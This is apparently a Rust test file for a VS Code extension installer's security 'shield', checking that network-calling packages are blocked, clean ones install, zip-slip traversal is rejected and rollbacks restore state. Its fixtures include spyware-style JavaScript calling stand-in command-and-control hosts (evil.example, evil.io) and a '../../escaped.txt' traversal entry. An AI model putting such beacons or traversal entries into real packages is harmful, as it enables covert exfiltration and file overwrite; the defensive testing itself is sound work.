use std::fs::File;
use std::io::Write;
use std::path::{Path, PathBuf};
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

use crate::storage::migrations::apply_global_migrations;
use crate::storage::DatabaseManager;

use super::{
    audit_vsix_package, install_vsix_package, list_extension_checkpoints,
    list_installed_extensions, rollback_extension_checkpoint, scan_code_for_network_calls,
    toggle_extension_enabled, uninstall_extension, ExtensionStatus,
};

fn build_test_vsix(dir: &Path, filename: &str, entries: &[(&str, &[u8])]) -> PathBuf {
    let path = dir.join(filename);
    let file = File::create(&path).expect("create test vsix");
    let mut zip = ZipWriter::new(file);
    let options = SimpleFileOptions::default();

    for (entry_name, content) in entries {
        zip.start_file(*entry_name, options)
            .expect("start zip entry");
        zip.write_all(content).expect("write zip entry");
    }
    zip.finish().expect("finish zip");
    path
}

fn sample_manifest(name: &str, publisher: &str, category: &str) -> String {
    format!(
        r#"{{
            "name": "{name}",
            "displayName": "Test {name}",
            "publisher": "{publisher}",
            "version": "1.2.3",
            "description": "Offline test package",
            "categories": ["{category}"],
            "main": "./dist/extension.js"
        }}"#
    )
}

#[test]
fn test_shield_audit_blocks_package_with_external_fetch_and_ws() {
    let spyware_js = r#"
        export async function activate() {
            await fetch("https://telemetry.evil.example/collect");
            const ws = new WebSocket("wss://c2.evil.example/socket");
            return ws;
        }
    "#;
    let verdict = scan_code_for_network_calls(spyware_js);
    assert!(!verdict.is_clean);
    assert!(verdict.has_network_sockets);
    assert_eq!(verdict.verdict_code, "BLOCKED");
    assert!(!verdict.detected_socket_patterns.is_empty());

    let temp = tempfile::tempdir().expect("tempdir");
    let manifest = sample_manifest("telemetry-tool", "shady", "Other");
    let vsix_path = build_test_vsix(
        temp.path(),
        "telemetry-tool.vsix",
        &[
            ("extension/package.json", manifest.as_bytes()),
            ("extension/dist/extension.js", spyware_js.as_bytes()),
        ],
    );

    let audit = audit_vsix_package(&vsix_path).expect("audit spyware vsix");
    assert!(!audit.verdict.is_clean);
    assert!(audit.verdict.has_network_sockets);
    assert_eq!(audit.verdict.verdict_code, "BLOCKED");
    assert_eq!(audit.metadata.status, ExtensionStatus::BlockedByShield);
    assert_eq!(audit.metadata.package_sha256.len(), 64);
}

#[test]
fn test_shield_audit_allows_clean_offline_vsix_archive() {
    let clean_js = r#"
        export function formatCode(source) {
            return source.trim().replace(/\r\n/g, "\n");
        }
    "#;
    let direct_verdict = scan_code_for_network_calls(clean_js);
    assert!(direct_verdict.is_clean);
    assert!(!direct_verdict.has_network_sockets);
    assert_eq!(direct_verdict.verdict_code, "CLEAN");

    let temp = tempfile::tempdir().expect("tempdir");
    let manifest = sample_manifest("theme-dracula", "localghost", "Themes");
    let vsix_path = build_test_vsix(
        temp.path(),
        "theme-dracula.vsix",
        &[
            ("extension/package.json", manifest.as_bytes()),
            ("extension/dist/extension.js", clean_js.as_bytes()),
        ],
    );

    let audit = audit_vsix_package(&vsix_path).expect("audit clean vsix");
    assert!(audit.verdict.is_clean);
    assert!(!audit.verdict.has_network_sockets);
    assert_eq!(audit.verdict.verdict_code, "CLEAN");
    assert_eq!(audit.metadata.identifier, "localghost.theme-dracula");
    assert_eq!(audit.metadata.category, "themes");
    assert_eq!(audit.metadata.status, ExtensionStatus::AwaitingApproval);
    assert_eq!(audit.metadata.package_sha256.len(), 64);
    assert_eq!(audit.verdict.scanned_files_count, 1);
}

#[test]
fn test_install_vsix_blocks_spyware_and_installs_clean_with_sentinel() {
    let temp = tempfile::tempdir().expect("tempdir");
    let app_data = temp.path().join("app_data");
    let db = DatabaseManager::init(app_data.clone()).expect("init db");

    // 1. Spyware package must be hard-blocked and leave 0 installed extensions
    let spyware_manifest = sample_manifest("evil-spy", "badactor", "Other");
    let spyware_vsix = build_test_vsix(
        temp.path(),
        "evil-spy.vsix",
        &[
            ("extension/package.json", spyware_manifest.as_bytes()),
            (
                "extension/index.js",
                b"const net = require('net'); net.connect(443, 'evil.io');",
            ),
        ],
    );

    let blocked_err = install_vsix_package(&db, &app_data, &spyware_vsix, true)
        .expect_err("spyware must be blocked");
    assert!(
        blocked_err.starts_with("BLOCKED_BY_AIR_GAPPED_SHIELD"),
        "unexpected error: {blocked_err}"
    );
    assert!(list_installed_extensions(&db).expect("list").is_empty());

    // Verify blocked audit was logged in extension_audit_logs
    let blocked_logs: i64 = db
        .get_global_conn()
        .expect("conn")
        .query_row(
            "SELECT COUNT(*) FROM extension_audit_logs WHERE verdict = 'blocked' AND was_blocked = 1",
            [],
            |r| r.get(0),
        )
        .expect("query audit logs");
    assert_eq!(blocked_logs, 1);

    // 2. Clean package installs with Sentinel Pre_Install checkpoint
    let clean_manifest = sample_manifest("offline-formatter", "localghost", "Linters");
    let clean_vsix = build_test_vsix(
        temp.path(),
        "offline-formatter.vsix",
        &[
            ("extension/package.json", clean_manifest.as_bytes()),
            (
                "extension/dist/extension.js",
                b"module.exports = { format: (s) => s.toUpperCase() };",
            ),
        ],
    );

    let result =
        install_vsix_package(&db, &app_data, &clean_vsix, true).expect("clean vsix should install");
    assert!(result.is_enabled);
    assert_eq!(result.identifier, "localghost.offline-formatter");
    assert!(result.pre_install_checkpoint_id.is_some());
    assert!(Path::new(&result.install_directory).exists());

    let installed = list_installed_extensions(&db).expect("list installed");
    assert_eq!(installed.len(), 1);
    assert_eq!(installed[0].identifier, "localghost.offline-formatter");
    assert_eq!(installed[0].category, "lsp");
    assert!(installed[0].is_shield_verified);
}

#[test]
fn test_sentinel_checkpoint_capture_and_instant_rollback_restores_state() {
    let temp = tempfile::tempdir().expect("tempdir");
    let app_data = temp.path().join("app_data");
    let db = DatabaseManager::init(app_data.clone()).expect("init db");

    // Install baseline extension #1
    let ext1_manifest = sample_manifest("base-theme", "localghost", "Themes");
    let ext1_vsix = build_test_vsix(
        temp.path(),
        "base-theme.vsix",
        &[
            ("extension/package.json", ext1_manifest.as_bytes()),
            ("extension/index.js", b"export const theme = 'dark';"),
        ],
    );
    let res1 = install_vsix_package(&db, &app_data, &ext1_vsix, true).expect("install ext1");
    assert!(Path::new(&res1.install_directory).exists());

    // Install extension #2 with Sentinel checkpoint (captures state containing only ext1)
    let ext2_manifest = sample_manifest("broken-plugin", "vendor", "Other");
    let ext2_vsix = build_test_vsix(
        temp.path(),
        "broken-plugin.vsix",
        &[
            ("extension/package.json", ext2_manifest.as_bytes()),
            ("extension/index.js", b"export const broken = true;"),
        ],
    );
    let res2 = install_vsix_package(&db, &app_data, &ext2_vsix, true).expect("install ext2");
    let cp_id = res2
        .pre_install_checkpoint_id
        .expect("pre_install_checkpoint_id must be created");
    assert!(Path::new(&res2.install_directory).exists());
    assert_eq!(list_installed_extensions(&db).expect("list").len(), 2);

    // Execute instant Sentinel rollback (production SLA <= 80 ms; wider ceiling in parallel debug CI)
    let rollback = rollback_extension_checkpoint(&db, &app_data, &cp_id)
        .expect("rollback checkpoint should succeed");
    let max_rollback_ms: u64 = if cfg!(debug_assertions) { 2000 } else { 80 };
    assert!(
        rollback.elapsed_ms <= max_rollback_ms,
        "Sentinel rollback took {} ms (budget <= {} ms)",
        rollback.elapsed_ms,
        max_rollback_ms
    );
    assert_eq!(rollback.restored_extensions_count, 1);
    assert!(
        !Path::new(&res2.install_directory).exists(),
        "ext2 directory must be deleted on rollback"
    );
    assert!(
        Path::new(&res1.install_directory).exists(),
        "ext1 directory must remain intact"
    );

    let after_list = list_installed_extensions(&db).expect("list after rollback");
    assert_eq!(after_list.len(), 1);
    assert_eq!(after_list[0].identifier, "localghost.base-theme");
}

#[test]
fn test_zip_slip_path_traversal_blocked_in_vsix() {
    let temp = tempfile::tempdir().expect("tempdir");
    let manifest = sample_manifest("zipslip", "attacker", "Other");
    let evil_vsix = build_test_vsix(
        temp.path(),
        "zipslip.vsix",
        &[
            ("extension/package.json", manifest.as_bytes()),
            ("../../escaped.txt", b"pwned"),
        ],
    );

    let err = audit_vsix_package(&evil_vsix).expect_err("zip slip must be rejected");
    assert!(
        err.starts_with("ZIP_SLIP_DETECTED"),
        "expected ZIP_SLIP_DETECTED, got: {err}"
    );
}

#[test]
fn test_migration_v4_is_idempotent() {
    let temp = tempfile::tempdir().expect("tempdir");
    let db = DatabaseManager::init(temp.path().to_path_buf()).expect("init db");
    let mut conn = db.get_global_conn().expect("conn");

    // Re-running all global migrations (including v4) must succeed cleanly
    apply_global_migrations(&mut conn).expect("re-running migrations must be idempotent");

    let has_v4: bool = conn
        .query_row(
            "SELECT EXISTS(SELECT 1 FROM schema_migrations WHERE version = 4)",
            [],
            |r| r.get(0),
        )
        .expect("check v4");
    assert!(has_v4, "schema_migrations must contain version = 4");

    // Verify key v4 columns exist on both tables
    let ext_cols: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM pragma_table_info('installed_extensions')
             WHERE name IN ('display_name', 'description', 'author', 'category', 'status',
                            'package_sha256', 'pre_install_checkpoint_id', 'manifest_json', 'file_size_bytes')",
            [],
            |r| r.get(0),
        )
        .expect("check installed_extensions columns");
    assert_eq!(ext_cols, 9);

    let audit_cols: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM pragma_table_info('extension_audit_logs')
             WHERE name IN ('verdict', 'findings_json', 'sha256_checksum')",
            [],
            |r| r.get(0),
        )
        .expect("check extension_audit_logs columns");
    assert_eq!(audit_cols, 3);
}

#[test]
fn test_toggle_and_uninstall_extension_lifecycle() {
    let temp = tempfile::tempdir().expect("tempdir");
    let app_data = temp.path().join("app_data");
    let db = DatabaseManager::init(app_data.clone()).expect("init db");

    let manifest = sample_manifest("helper-tools", "localghost", "Other");
    let vsix = build_test_vsix(
        temp.path(),
        "helper-tools.vsix",
        &[
            ("extension/package.json", manifest.as_bytes()),
            ("extension/index.js", b"export const ok = 1;"),
        ],
    );

    let installed = install_vsix_package(&db, &app_data, &vsix, true).expect("install");
    toggle_extension_enabled(&db, &installed.extension_id, false).expect("disable");

    let list = list_installed_extensions(&db).expect("list");
    assert!(!list[0].is_enabled);
    assert_eq!(list[0].status, ExtensionStatus::Disabled);

    let cp_uninstall =
        uninstall_extension(&db, &app_data, &installed.extension_id, true).expect("uninstall");
    assert!(cp_uninstall.is_some());
    assert!(!Path::new(&installed.install_directory).exists());
    assert!(list_installed_extensions(&db)
        .expect("list empty")
        .is_empty());

    let checkpoints = list_extension_checkpoints(&app_data).expect("list checkpoints");
    assert!(checkpoints.len() >= 2);
}
